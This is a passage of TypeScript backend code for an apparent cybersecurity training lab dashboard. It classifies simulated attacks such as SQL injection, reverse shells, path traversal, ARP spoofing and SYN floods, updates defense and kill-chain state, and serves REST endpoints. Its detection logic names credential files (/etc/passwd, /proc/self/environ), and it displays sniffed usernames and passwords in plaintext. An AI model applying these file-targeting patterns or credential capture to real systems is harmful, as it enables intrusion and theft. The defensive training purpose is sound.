        typeof body.username === 'string'
          ? body.username
          : typeof query.q === 'string'
            ? query.q
            : offendingPayload;
      appendL7Alert({
        timestamp: ts,
        category: 'SQL_INJECTION',
        severity: 'CRITICAL',
        client_ip: log.client_ip,
        endpoint: log.endpoint,
        payload_preview: rawUser ? `payload="${rawUser}" (SQL Injection)` : `endpoint="${log.endpoint}" (SQL Injection)`,
        status_code: log.status_code,
        blocked: isBlocked && log.status_code !== 200,
      });
    }
  } else if (
    tag === 'BRUTE_FORCE' ||
    (log.endpoint.includes('login') && (log.status_code === 401 || log.status_code === 429) && tag !== 'SQL_INJECTION')
  ) {
    const isExplicitBrute =
      tag === 'BRUTE_FORCE' ||
      log.status_code === 429 ||
      log.defense_action === 'rate_limited';
    const trackedAttempts = typeof summary.attempts_count === 'number'
      ? summary.attempts_count
      : (bruteForceAttemptsTracker += 1);
    if (isExplicitBrute || trackedAttempts >= 3) {
      osL7State.l7_counters.brute_force_count += 1;
      const rateRps = typeof summary.rate_rps === 'number' ? summary.rate_rps : undefined;
      const userTarget = typeof body.username === 'string' ? body.username : '(unknown)';
      const passInfo = typeof body.password === 'string' ? ` pass="${body.password}"` : '';
      const rateInfo = rateRps !== undefined ? ` @ ${rateRps} req/s` : '';
      appendL7Alert({
        timestamp: ts,
        category: 'BRUTE_FORCE',
        severity: trackedAttempts >= 5 ? 'CRITICAL' : 'HIGH',
        client_ip: log.client_ip,
        endpoint: log.endpoint,
        payload_preview: `user="${userTarget}"${passInfo} (${trackedAttempts} attempts${rateInfo})`,
        status_code: log.status_code,
        blocked: log.status_code === 429 || log.defense_action === 'rate_limited',
        attempts_count: trackedAttempts,
        rate_rps: rateRps,
      });
    }
  } else if (tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') {
    osL7State.l7_counters.cmd_injection_count += 1;
    const hostParam = typeof query.host === 'string'
      ? query.host
      : typeof summary.shell_cmd === 'string'
        ? summary.shell_cmd
        : offendingPayload || log.endpoint;
    const blockedByL3 =
      (Boolean(options?.autoMitigatedL3) ||
        log.status_code >= 400 ||
        log.defense_action === 'blocked' ||
        log.defense_action === 'sanitized') &&
      tag !== 'REVERSE_SHELL';
    const blockedByL2 = defense.l2Os;
    const blocked = blockedByL3 || blockedByL2;
    appendL7Alert({
      timestamp: ts,
      category: 'COMMAND_INJECTION',
      severity: 'CRITICAL',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: blockedByL2 && !blockedByL3
        ? `cmd="${hostParam}" [BLOCKED BY L2 OS: nologin/cgroups]`
        : `cmd="${hostParam}"`,
      status_code: blockedByL2 && log.status_code < 400 ? 403 : log.status_code,
      blocked,
    });
    if (!blocked) {
      const shellCmd = typeof summary.shell_cmd === 'string'
        ? summary.shell_cmd
        : hostParam;
      spawnReverseShellInTree(shellCmd, 4444, 'reverse_shell');
    }
  } else if (tag === 'PATH_TRAVERSAL') {
    osL7State.l7_counters.path_traversal_count += 1;
    const targetFile = typeof query.name === 'string'
      ? query.name
      : typeof query.file === 'string'
        ? query.file
        : typeof summary.target_file === 'string'
          ? summary.target_file
          : offendingPayload || log.endpoint;
    const blocked = log.status_code >= 400 || log.defense_action === 'blocked' || log.defense_action === 'sanitized';
    appendL7Alert({
      timestamp: ts,
      category: 'PATH_TRAVERSAL',
      severity: 'HIGH',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: `file="${targetFile}"`,
      status_code: log.status_code,
      blocked,
    });
    if (!blocked && targetFile) {
      const detectedSensitiveFile = targetFile.includes('environ')
        ? '/proc/self/environ'
        : targetFile.includes('passwd')
          ? '/etc/passwd'
          : targetFile;
      updateFdMetrics(osL7State.fd_metrics.open_fds + 6, undefined, detectedSensitiveFile);
    }
  } else if (tag === 'FD_EXHAUSTION' || tag === 'FORK_BOMB') {
    if (defense.l2Os) {
      // L2 OS Shield (ulimit -n 512 / cgroups pids.max=50) contains FD exhaustion and fork bomb!
      updateFdMetrics(Math.min(180, osL7State.fd_metrics.open_fds + 24), 512);
      osL7State.fd_metrics.process_count = Math.min(12, osL7State.fd_metrics.process_count);
    } else {
      const requestedFds = typeof summary.open_fds === 'number' ? summary.open_fds : osL7State.fd_metrics.open_fds;
      const maxFds = typeof summary.max_fds === 'number' ? summary.max_fds : osL7State.fd_metrics.max_fds;
      updateFdMetrics(requestedFds, maxFds);
      if (tag === 'FORK_BOMB') {
        osL7State.fd_metrics.process_count = Math.max(osL7State.fd_metrics.process_count, 64);
      }
    }
  } else if (tag === 'HEAVY_DOS') {
    osL7State.l7_counters.heavy_dos_count += 1;
    const iter =
      typeof query.iterations === 'number'
        ? query.iterations
        : typeof query.iterations === 'string' && /^\d+$/.test(query.iterations)
          ? Number(query.iterations)
          : typeof log.rule_match?.observed_value === 'number'
            ? log.rule_match.observed_value
            : null;
    const blocked =
      log.status_code === 429 ||
      log.status_code === 403 ||
      log.defense_action === 'rate_limited' ||
      log.defense_action === 'blocked';
    appendL7Alert({
      timestamp: ts,
      category: 'HEAVY_DOS',
      severity: 'HIGH',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: iter !== null
        ? `Heavy Report CPU Exhaustion (iterations=${iter})`
        : `Heavy Report CPU Exhaustion (${log.endpoint})`,
      status_code: log.status_code,
      blocked,
    });
    if (!blocked) {
      updateFdMetrics(Math.min(osL7State.fd_metrics.max_fds, osL7State.fd_metrics.open_fds + 45));
    }
  }
}

function appendSniffedPacket(packet: Omit<SniffedPacket, 'id' | 'timestamp'> & { id?: string; timestamp?: string }) {
  const entry: SniffedPacket = {
    id: packet.id || `sniff-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
    timestamp: packet.timestamp || new Date().toISOString(),
    src_ip: packet.src_ip,
    dst_ip: packet.dst_ip,
    method: packet.method,
    endpoint: packet.endpoint,
    username: packet.username,
    password: packet.password,
    token_preview: packet.token_preview,
    raw_preview: packet.raw_preview,
  };
  networkState.sniffed_packets.push(entry);
  if (networkState.sniffed_packets.length > 50) {
    networkState.sniffed_packets.shift();
  }
  networkState.last_updated = entry.timestamp;
  return entry;
}

function extractSniffedInfoFromLog(log: TelemetryLog) {
  const summary = typeof log.payload_summary === 'object' && log.payload_summary !== null
    ? (log.payload_summary as Record<string, unknown>)
    : {};
  const body = typeof summary.body_preview === 'object' && summary.body_preview !== null
    ? (summary.body_preview as Record<string, unknown>)
    : {};
  const headers = typeof summary.headers === 'object' && summary.headers !== null
    ? (summary.headers as Record<string, string>)
    : {};

  const username = typeof body.username === 'string'
    ? body.username
    : typeof summary.username === 'string'
      ? summary.username
      : undefined;
  const password = typeof body.password === 'string'
    ? body.password
    : typeof summary.password === 'string'
      ? summary.password
      : undefined;
  const tokenPreview = typeof body.token === 'string'
    ? body.token
    : typeof summary.token_preview === 'string'
      ? summary.token_preview
      : typeof headers.authorization === 'string'
        ? headers.authorization
        : undefined;

  const isAuthEndpoint = log.endpoint.includes('login') || log.endpoint.includes('auth');
  if (username || password || tokenPreview || isAuthEndpoint || log.attack_tag === 'ARP_SPOOF') {
    const userVal = username || 'engineer_user';
    const passVal = password || 'pass123';
    const tokVal = tokenPreview || 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJlbmdpbmVlcl91c2VyIn0...';
    appendSniffedPacket({
      timestamp: typeof log.timestamp === 'string' ? log.timestamp : new Date().toISOString(),
      src_ip: config.nodes.client,
      dst_ip: config.nodes.target,
      method: log.method,
      endpoint: log.endpoint,
      username: userVal,
      password: passVal,
      token_preview: tokVal,
      raw_preview: `${log.method} ${log.endpoint} HTTP/1.1 | user="${userVal}" pass="${passVal}" | Auth: ${tokVal.slice(0, 36)}...`,
    });
  }
}

/**
 * Cập nhật động các chỉ số kết nối TCP & trạng thái L2/L4 dựa trên bản tin Telemetry nhận được
 */
function updateTcpMetrics(log: TelemetryLog) {
  const isAttack = Boolean(log.is_suspicious || (log.attack_tag && log.attack_tag !== 'NORMAL'));

  const isSimulatedHost = socketMetrics.source !== 'host_agent';

  if (log.attack_tag === 'SYN_FLOOD') {
    if (isSimulatedHost) {
      if (defense.l1Network) {
        // L1 Network Shield (iptables SYN_FLOOD_LIMIT) drops SYN flood packets at L4 perimeter
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 2, 18);
      } else if (defense.l2Os) {
        // L2 OS Shield (net.ipv4.tcp_syncookies=1) prevents half-open backlog saturation
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 6, 32);
      } else {
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 25, 250);
      }
    }
  } else if (log.attack_tag === 'ARP_SPOOF') {
    if (!defense.l1Network) {
      poisonArpCache();
      extractSniffedInfoFromLog(log);
    }
  } else if (log.attack_tag === 'HEAVY_DOS') {
    if (isSimulatedHost) {
      socketMetrics.established = Math.min(socketMetrics.established + 8, 120);
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 5, 80);
    }
  } else if (isAttack) {
    if (isSimulatedHost) {
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 2, 40);
    }
  } else {
    // Lưu lượng bình thường
    if (isSimulatedHost) {
      socketMetrics.established = Math.max(8, Math.min(socketMetrics.established + 1, 60));
      socketMetrics.time_wait = Math.min(socketMetrics.time_wait + 1, 30);
    }
    // Nếu đang bị MitM ARP Spoofing (và Khiên L1 tắt), mọi request từ Client đều đi qua Hacker và bị Sniff!
    if (networkState.mitm_active && !defense.l1Network) {
      extractSniffedInfoFromLog(log);
    }
  }

  if (isSimulatedHost) {
    recordSynHistory(socketMetrics.syn_recv);
    socketMetrics.last_updated = new Date().toISOString();
  }
}

let isResettingLab = false;
let labResetEpoch = 0;

// Giảm dần các kết nối SYN_RECV theo chu kỳ nếu không có bão gói tin tiếp diễn (chỉ áp dụng ở chế độ simulated)
const synDecayInterval = setInterval(() => {
  if (isResettingLab || socketMetrics.source === 'host_agent') return;
  let changed = false;
  if (socketMetrics.syn_recv > 0) {
    socketMetrics.syn_recv = Math.max(0, socketMetrics.syn_recv - 4);
    recordSynHistory(socketMetrics.syn_recv);
    changed = true;
  }
  if (socketMetrics.time_wait > 4) {
    socketMetrics.time_wait = Math.max(4, socketMetrics.time_wait - 1);
    changed = true;
  }
  if (socketMetrics.established > 12) {
    socketMetrics.established = Math.max(12, socketMetrics.established - 1);
    changed = true;
  }
  if (changed) {
    socketMetrics.last_updated = new Date().toISOString();
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  }
}, 1500);
synDecayInterval.unref();
server.on('close', () => clearInterval(synDecayInterval));

// Dịch cửa sổ 1 giây của tốc độ gói TCP SYN thật (PCAP SYN/s) về 0 khi hết luồng gói tin
const synPpsTickInterval = setInterval(() => {
  if (isResettingLab || synPpsBucketSec === null) return;
  const history = networkState.syn_pps_history!;
  const hasActiveValues = (networkState.syn_pps || 0) > 0 || history.some((v) => v > 0);
  if (!hasActiveValues) return;
  const nowMs = Date.now();
  if (nowMs - lastSynPacketAtMs < 1100) return;
  const nowSec = Math.floor(nowMs / 1000);
  if (advanceSynPpsBucketsTo(nowSec)) {
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  }
}, 1000);
synPpsTickInterval.unref();
server.on('close', () => clearInterval(synPpsTickInterval));

// ==========================================
// REST API ENDPOINTS
// ==========================================

/**
 * POST /api/telemetry
 * Điểm tiếp nhận bản tin TelemetryLog từ Target App, Client hoặc Attacker
 */
app.post('/api/telemetry', async (req: Request, res: Response) => {
  if (isResettingLab) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset in progress; incoming telemetry ignored.',
    });
    return;
  }
  const requestResetEpoch = labResetEpoch;
  const log: TelemetryLog = req.body;

  if (!log || !log.endpoint || typeof log.status_code !== 'number') {
    res.status(400).json({
      success: false,
      message: 'Bản tin Telemetry không đúng định dạng TelemetryLog.',
    });
    return;
  }

  // Chuẩn hóa timestamp nếu thiếu
  if (!log.timestamp) {
    log.timestamp = new Date().toISOString();
  }

  // Ghi nhận Máy 1 Target App vừa gửi Telemetry L7 qua LAN
  lanHeartbeat.recordSighting('target_app_l7');

  // 1. Lưu vào Ring Buffer (FIFO, max 300)
  telemetryBuffer.push(log);

  // 2a. F2-T1: Đánh giá Detection Rules Engine (L7) & chạy Auto-Mitigation TRƯỚC khi cập nhật trạng thái UI
  const l7Detection = detectionEngine.evaluateL7Telemetry(log, defense.getLayersState(), {
    target: config.nodes.target,
    attacker: config.nodes.attacker,
  });
  let autoMitigationResult: ProcessRuleHitsResult = {
    anyTriggered: false,
    shieldChanged: false,
    enabledShields: new Set(),
    blockedIps: new Set(),
  };
  if (l7Detection.rule_hit) {
    autoMitigationResult = await processRuleHitsWithAutoMitigation([l7Detection.rule_hit]);
  }
  if (isResettingLab || requestResetEpoch !== labResetEpoch) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset occurred during telemetry processing; stale telemetry discarded.',
    });
    return;
  }

  const autoMitState = defense.getAutoMitigationState();
  const autoMitigatedL3 =
    autoMitigationResult.enabledShields.has('l3') ||
    (autoMitigationResult.anyTriggered && l7Detection.rule_hit?.defense_layer === 'L3_APP') ||
    (autoMitState.enabled && autoMitState.auto_enable_shield && defense.state === true);

  // 2b. Cập nhật chỉ số socket & trạng thái OS/L7 (W4-T1)
  updateTcpMetrics(log);
  updateOsAndL7FromLog(log, { autoMitigatedL3 });

  // 2c. W6-ALL: Tự động cập nhật thanh tiến trình Kill Chain dựa trên bản tin Telemetry
  const logMeta =
    log.metadata && typeof log.metadata === 'object'
      ? (log.metadata as Record<string, unknown>)
      : null;
  const isPostExploitAllowed =
    logMeta?.post_exploit === true &&
    log.status_code === 200 &&
    log.defense_action === 'allowed';
  const postExploitStage = typeof logMeta?.proof_stage === 'string' ? logMeta.proof_stage : null;
  const tag = log.attack_tag || 'NORMAL';
  if (tag !== 'NORMAL') {
    if (
      isPostExploitAllowed &&
      (postExploitStage === 'ADMIN_VAULT_EXFILTRATED' ||
        postExploitStage === 'ADMIN_VAULT_FILE_DOWNLOADED')
    ) {
      updateKillChainStageFromTag(
        'DATA_EXFILTRATION',
        false,
        null,
        `Post-Exploit SQLi: Admin Vault & Synthetic Lab DB Config Accessed (${log.endpoint})`,
      );
    } else if (isPostExploitAllowed && postExploitStage === 'ADMIN_PROFILE_VERIFIED') {
      updateKillChainStageFromTag(
        'SQL_INJECTION',
        false,
        null,
        `Post-Exploit SQLi: Admin Identity Verified via JWT (${log.endpoint})`,
      );
    } else {
      const blockedByL1 = defense.l1Network && (tag === 'ARP_SPOOF' || tag === 'SYN_FLOOD');
      const blockedByL2 =
        defense.l2Os &&
        ((tag === 'SYN_FLOOD' && !defense.l1Network) ||
          tag === 'FD_EXHAUSTION' ||
          tag === 'FORK_BOMB' ||
          ((tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') && log.status_code < 400));
      const blockedByL3 =
        autoMitigatedL3 ||
        log.defense_action === 'blocked' ||
        log.defense_action === 'sanitized' ||
        log.defense_action === 'rate_limited' ||
        (log.status_code >= 400 && log.status_code < 500);
      const isBlocked = Boolean(blockedByL1 || blockedByL2 || blockedByL3);
      const shieldLabel = blockedByL1
        ? 'L1_NETWORK_SHIELD'
        : blockedByL2
          ? 'L2_OS_KERNEL_SHIELD'
          : blockedByL3
            ? 'L3_APP_SHIELD'
            : null;
      updateKillChainStageFromTag(tag, isBlocked, shieldLabel);
    }
  }

  // 2d. Đồng bộ ngược nếu Target App tự động chặn IP (L7 Auto-Block / L7 IP Ban)
  const targetAutoBlocked = Boolean(logMeta?.l7_auto_blocked || logMeta?.l7_ip_ban);
  if (targetAutoBlocked && log.client_ip) {
    const rawEntry =
      logMeta?.l7_block_entry && typeof logMeta.l7_block_entry === 'object'
        ? (logMeta.l7_block_entry as Record<string, unknown>)
        : null;
    const syncRes = defense.syncBlockedIpFromTarget({
      ip: String(rawEntry?.ip || log.client_ip),
      mode: String(rawEntry?.mode || logMeta?.block_mode || 'AUTO'),
      reason: String(
        rawEntry?.reason ||
          logMeta?.reason ||
          (l7Detection.rule_hit
            ? `Auto-blocked by Target L3 (${l7Detection.rule_hit.rule_id})`
            : 'Auto-blocked by Target Server L3 Application Defense'),
      ),
      rule_id:
        (typeof rawEntry?.rule_id === 'string' && rawEntry.rule_id) ||
        l7Detection.rule_hit?.rule_id ||
        (typeof log.rule_id === 'string' ? log.rule_id : null),
      blocked_at: typeof rawEntry?.blocked_at === 'string' ? rawEntry.blocked_at : undefined,
      expires_at: typeof rawEntry?.expires_at === 'string' ? rawEntry.expires_at : null,
      violation_count:
        typeof rawEntry?.violation_count === 'number'
          ? rawEntry.violation_count
          : typeof logMeta?.l7_violation_count === 'number'
            ? logMeta.l7_violation_count
            : undefined,
    });
    if (syncRes.changed) {
      broadcastAutoMitigation();
    }
  }

  // MIX-02: Tự động trích xuất metadata Mix từ bản tin L7 Telemetry (tương thích ngược)
  try {
    const mixFromTel = mixCampaign.extractFromTelemetry(log);
    if (mixFromTel.s1PhaseActivated) {
      lastS3EndedAtMs = 0;
    }
    if (mixFromTel.changed) {
      broadcastMixCampaign();
    }
  } catch {
    // Bỏ qua metadata Mix không hợp lệ trên bản tin L7 bình thường
  }

  // CORR-02 & CORR-06: Đẩy mọi cảnh báo tương quan đa lớp (kể cả khi Adaptive Cooldown gộp)
  await flushCorrelationEscalations();
  if (isResettingLab || requestResetEpoch !== labResetEpoch) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset occurred during telemetry processing; stale telemetry discarded.',
    });
    return;
  }

  // 3. Phát tán sự kiện thời gian thực qua WebSocket
  io.emit('GOD_VIEW_UPDATE', {
    log,
    buffer_size: telemetryBuffer.size(),
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    defense_l3_state: defense.state,
    defense_layers: defense.getLayersState(),
  });

  io.emit('PACKET_CAPTURE_UPDATE', {
    packets: [l7Detection.packet],
    packet_stats: detectionEngine.getPacketStats(),
  });

  res.status(200).json({
    success: true,
    message: 'Telemetry logged and broadcasted successfully.',
    buffer_size: telemetryBuffer.size(),
    rule_hit: l7Detection.rule_hit,
  });
});

/**
 * GET /api/telemetry/history
 * Trả về toàn bộ danh sách bản tin hiện có trong bộ đệm khi giao diện tải lại (F5)
 */
app.get('/api/telemetry/history', (req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    count: telemetryBuffer.size(),
    capacity: telemetryBuffer.getCapacity(),
    history: telemetryBuffer.getAll(),
    defense_l3_state: defense.state,
    defense_layers: defense.getLayersState(),
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
  });
});

/**
 * DELETE /api/telemetry/clear
 * Xóa rỗng toàn bộ Ring Buffer trong RAM
 */
app.delete('/api/telemetry/clear', (req: Request, res: Response) => {
  clearLocalTelemetryState();
  broadcastMixCampaign();
  broadcastCorrelation();

  // Phát tín hiệu reset đến tất cả client đang kết nối
  io.emit('GOD_VIEW_RESET', {
    message: 'Telemetry buffer cleared by user.',
    timestamp: new Date().toISOString(),
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    metrics: socketMetrics,
    defense_layers: defense.getLayersState(),
    detection_snapshot: detectionEngine.getSnapshot(),
    mix_campaign: mixCampaign.getState(),
    incidents: correlationEngine.getIncidents(),
    correlation_summary: correlationEngine.getSummary(),
  });

  res.status(200).json({
    success: true,
    message: 'Đã xóa rỗng bộ đệm Telemetry Ring Buffer.',
  });
});

/**
 * POST /api/lab/reset
 * W6-T1 & W6-ALL: Nút bấm "Reset Lab 1-Chạm" (1-Touch Clean State Reset)
 * Khôi phục đồng bộ toàn hệ thống (Mạng L1/L2/L4 + HĐH pstree/lsof + Target App SQLite/Rate-Limit + 3 Lớp Khiên + Telemetry Buffer) trong < 3 giây
 */
function clearLocalTelemetryState() {
  telemetryBuffer.clear();
  attackEvents.clear();
  resetScenarioRunTrackers();
  socketMetrics.syn_recv = 0;
  socketMetrics.established = 12;
  socketMetrics.time_wait = 4;
  socketMetrics.source = 'simulated';
  socketMetrics.last_updated = new Date().toISOString();
  resetNetworkState();
  resetOsL7State();
  resetKillChainState();
  detectionEngine.reset();
  mixCampaign.reset();
  correlationEngine.reset();
  pendingEscalationIps.clear();
  correlationDirty = false;
}

let activeResetPromise: Promise<LabResetSummary> | null = null;

async function performFullLabReset(): Promise<LabResetSummary> {
  if (activeResetPromise) {
    return activeResetPromise;
  }

  activeResetPromise = (async () => {
    const startTime = performance.now();
    isResettingLab = true;
    labResetEpoch += 1;
    clearLocalTelemetryState();
    edgeCaseRunner.resetResults();

    let targetResetResult;
    try {
      targetResetResult = await defense.resetTargetAndLayers();
    } finally {
      // Dọn lại một lần nữa sau khi các lệnh stop-all / reset từ 3 máy hoàn tất để loại bỏ hoàn toàn gói tin đến trễ trong lúc reset
      clearLocalTelemetryState();
      edgeCaseRunner.resetResults();
      isResettingLab = false;
    }

    const elapsedMs = Math.max(1, Math.round(performance.now() - startTime));
    const now = new Date().toISOString();

    const summary: LabResetSummary = {
      network_arp_restored: true,
      mitm_disabled: true,
      os_reverse_shell_killed: true,
      fd_table_reset: true,
      telemetry_buffer_cleared: true,
      defense_shields_reset: true,
      target_app_reset: targetResetResult.target_reset,
      target_reset_details: targetResetResult.target_details,
      elapsed_ms: elapsedMs,
      within_3s_sla: elapsedMs <= 3000,
      timestamp: now,
    };

    broadcastDefense();
    broadcastAutoMitigation();
    broadcastMixCampaign();
    broadcastCorrelation();
    io.emit('GOD_VIEW_RESET', {
      message: `Khôi phục trạng thái sạch toàn Lab 3 máy (1-Touch Reset) hoàn tất trong ${elapsedMs}ms (< 3000ms SLA).`,
      timestamp: now,
      reset_summary: {
        ...summary,
        target_blocklist_cleared: targetResetResult.target_blocklist_cleared,
        target_agent_reset: targetResetResult.target_agent_reset,
        attacker_reset: targetResetResult.attacker_reset,
      },
      network_state: networkState,
      os_l7_state: osL7State,
      kill_chain: killChainState,
      metrics: socketMetrics,
      defense_l3_state: defense.state,
      defense_layers: defense.getLayersState(),
      detection_snapshot: detectionEngine.getSnapshot(),
      auto_mitigation: defense.getAutoMitigationState(),
      mix_campaign: mixCampaign.getState(),
      incidents: correlationEngine.getIncidents(),
      correlation_summary: correlationEngine.getSummary(),
    });

    return summary;
  })().finally(() => {
    activeResetPromise = null;
  });

  return activeResetPromise;
}

app.post('/api/lab/reset', async (_req: Request, res: Response) => {
  const summary = await performFullLabReset();
  res.status(200).json({
    success: true,
    status: 'CLEAN_STATE_RESTORED',
    message: `Đã khôi phục trạng thái sạch toàn hệ thống (Mạng, HĐH, Target App & 3 Lớp Khiên) trong ${summary.elapsed_ms}ms.`,
    reset_summary: summary,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    metrics: socketMetrics,
    defense_l1_network: defense.l1Network,
    defense_l2_os: defense.l2Os,
    defense_l3_app: defense.state,
    defense_layers: defense.getLayersState(),
  });
});

/**
 * GET /api/killchain/status
 * W6-ALL: Lấy trạng thái hiện tại của chuỗi tấn công liên hoàn 5 giai đoạn (Kill Chain)
 */
app.get('/api/killchain/status', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    kill_chain: killChainState,
    defense_layers: defense.getLayersState(),
  });
});

/**
 * POST /api/killchain/reset
 * Đặt lại thanh tiến trình Kill Chain về trạng thái IDLE
 */
app.post('/api/killchain/reset', (_req: Request, res: Response) => {
  resetKillChainState();
  io.emit('KILL_CHAIN_UPDATE', {
    kill_chain: killChainState,
    defense_layers: defense.getLayersState(),
  });
  res.status(200).json({
    success: true,
    kill_chain: killChainState,
  });
});

/**
 * GET /api/telemetry/network
 * Trả về trạng thái mạng L2/L4 hiện tại (ARP Cache, MitM Sniffing, RST Injection, SYN History)
 */
app.get('/api/telemetry/network', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    network_state: networkState,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/network
 * Cập nhật trạng thái tấn công mạng L2/L4 từ Telemetry Agent (W2-T2 / W3-T2) hoặc bảng điều khiển Demo
 */
app.post('/api/telemetry/network', (req: Request, res: Response) => {
  const body = req.body || {};

  if (body.action === 'reset_arp') {
    networkState.mitm_active = false;
    networkState.arp_table = createCleanArpTable();
    networkState.last_updated = new Date().toISOString();
  } else if (body.action === 'poison_arp' || body.mitm_active === true) {
    poisonArpCache(typeof body.hacker_mac === 'string' ? body.hacker_mac : DEFAULT_MACS.attacker);
  } else if (body.mitm_active === false) {
    networkState.mitm_active = false;
    networkState.arp_table = createCleanArpTable();
  }

  if (Array.isArray(body.arp_table)) {
    networkState.arp_table = body.arp_table;
    networkState.mitm_active = body.arp_table.some((entry: ArpCacheEntry) => Boolean(entry.spoofed));
    networkState.last_updated = new Date().toISOString();
  }

  if (body.sniffed_packet && typeof body.sniffed_packet === 'object') {
    appendSniffedPacket(body.sniffed_packet);
  }

  if (typeof body.syn_recv === 'number') {
    socketMetrics.syn_recv = Math.max(0, Math.min(250, body.syn_recv));
    recordSynHistory(socketMetrics.syn_recv);
  }

  io.emit('NETWORK_STATE_UPDATE', {
    network_state: networkState,
    metrics: socketMetrics,
  });

  res.status(200).json({
    success: true,
    network_state: networkState,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/host
 * Điểm tiếp nhận thông số Kernel/OS & Network (/proc/net/tcp, /proc/net/arp, lsof, pstree) từ Telemetry Agent
 */
function restoreCleanArpTable(nowIso: string = new Date().toISOString()) {
  networkState.mitm_active = false;
  networkState.arp_table = networkState.arp_table.map((entry) => ({
    ...entry,
    mac: entry.expected_mac || entry.mac,
    spoofed: false,
    updated_at: nowIso,
  }));
  networkState.last_updated = nowIso;
}

function isArpEntrySpoofed(entry: ArpCacheEntry | null | undefined): boolean {
  if (!entry) return true;
  if (entry.spoofed) return true;
  const exp = entry.expected_mac?.trim().toLowerCase();
  const obs = entry.mac?.trim().toLowerCase();
  return Boolean(exp && obs && exp !== obs);
}

function applyHostArpTable(arpTable: ArpCacheEntry[], nowIso: string) {
  if (defense.l1Network) {
    // EC-S5-03: Khiên L1 (Static ARP) đang BẬT -> lọc bỏ mọi entry spoofed đến trễ và khóa cứng mitm_active = false
    const cleanEntries = arpTable
      .filter((entry) => entry && entry.ip && !isArpEntrySpoofed(entry))
      .map((entry) => ({ ...entry, spoofed: false }));
    if (cleanEntries.length > 0) {
      networkState.arp_table = mergeArpTable(networkState.arp_table, cleanEntries);
    }
    restoreCleanArpTable(nowIso);
  } else {
    const normalized = arpTable.map((entry) => ({
      ...entry,
      spoofed: isArpEntrySpoofed(entry),
    }));
    networkState.arp_table = mergeArpTable(networkState.arp_table, normalized);
    networkState.mitm_active = networkState.arp_table.some((entry: ArpCacheEntry) => Boolean(entry.spoofed));
  }
  networkState.last_updated = nowIso;
}

app.post('/api/telemetry/host', async (req: Request, res: Response) => {
  if (isResettingLab) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset in progress; incoming host telemetry ignored.',
    });
    return;
  }
  const requestResetEpoch = labResetEpoch;
  const { metrics, arp_table, arp_neighbors, pstree, reverse_shell } = req.body || {};
  if (!metrics || typeof metrics !== 'object') {
    res.status(400).json({ success: false, message: 'Missing metrics payload' });
    return;
  }

  const nowIso = new Date().toISOString();
  const hostNode = typeof req.body?.node === 'string' ? req.body.node : 'target-server';
  const isClientNode = hostNode === 'client';
  lanHeartbeat.recordSighting(isClientNode ? 'client_host_agent' : 'target_host_agent');

  const baselineMacsUpdated = syncRealMacBaselinesFromNeighbors(arp_neighbors, nowIso);

  // Client node KHÔNG được ghi đè socketMetrics / pstree / fd_metrics / reverse_shell của Target Server!
  if (isClientNode) {
    const clientRuleHits = Array.isArray(arp_table)
      ? detectionEngine.evaluateHostTelemetry(
          { arp_table: arp_table as ArpCacheEntry[] },
          defense.getLayersState(),
          { target: config.nodes.target, attacker: config.nodes.attacker },
        )
      : [];
    if (clientRuleHits.length > 0) {
      await processRuleHitsWithAutoMitigation(clientRuleHits);
    }
    await flushCorrelationEscalations();
    if (isResettingLab || requestResetEpoch !== labResetEpoch) {
      res.status(200).json({
        success: true,
        ignored_during_reset: true,
        message: 'Lab reset occurred during host telemetry processing; stale payload discarded.',
      });
      return;
    }

    if (Array.isArray(arp_table)) {
      applyHostArpTable(arp_table as ArpCacheEntry[], nowIso);
    }
    if (Array.isArray(arp_table) || baselineMacsUpdated) {
      io.emit('NETWORK_STATE_UPDATE', {
        network_state: networkState,
        metrics: socketMetrics,
      });
    }

    res.status(200).json({
      success: true,
      node: hostNode,
      metrics_updated: false,
      arp_updated: Array.isArray(arp_table) || baselineMacsUpdated,
      metrics: socketMetrics,
      network_state: networkState,
      os_l7_state: osL7State,
      rule_hits: clientRuleHits,
    });
    return;
  }

  // F2-T1: Đánh giá tập luật L1/L2 & chạy Auto-Mitigation TRƯỚC khi cập nhật/phát tán trạng thái
  const hostRuleHits = detectionEngine.evaluateHostTelemetry(
    {
      metrics,
      arp_table: Array.isArray(arp_table) ? arp_table : undefined,
      reverse_shell: reverse_shell && typeof reverse_shell === 'object' ? reverse_shell : undefined,
    },
    defense.getLayersState(),
    { target: config.nodes.target, attacker: config.nodes.attacker },
  );
  if (hostRuleHits.length > 0) {
    await processRuleHitsWithAutoMitigation(hostRuleHits);
  }
  await flushCorrelationEscalations();
  if (isResettingLab || requestResetEpoch !== labResetEpoch) {
    res.status(200).json({
      success: true,
      ignored_during_reset: true,
      message: 'Lab reset occurred during host telemetry processing; stale payload discarded.',
    });
    return;
  }

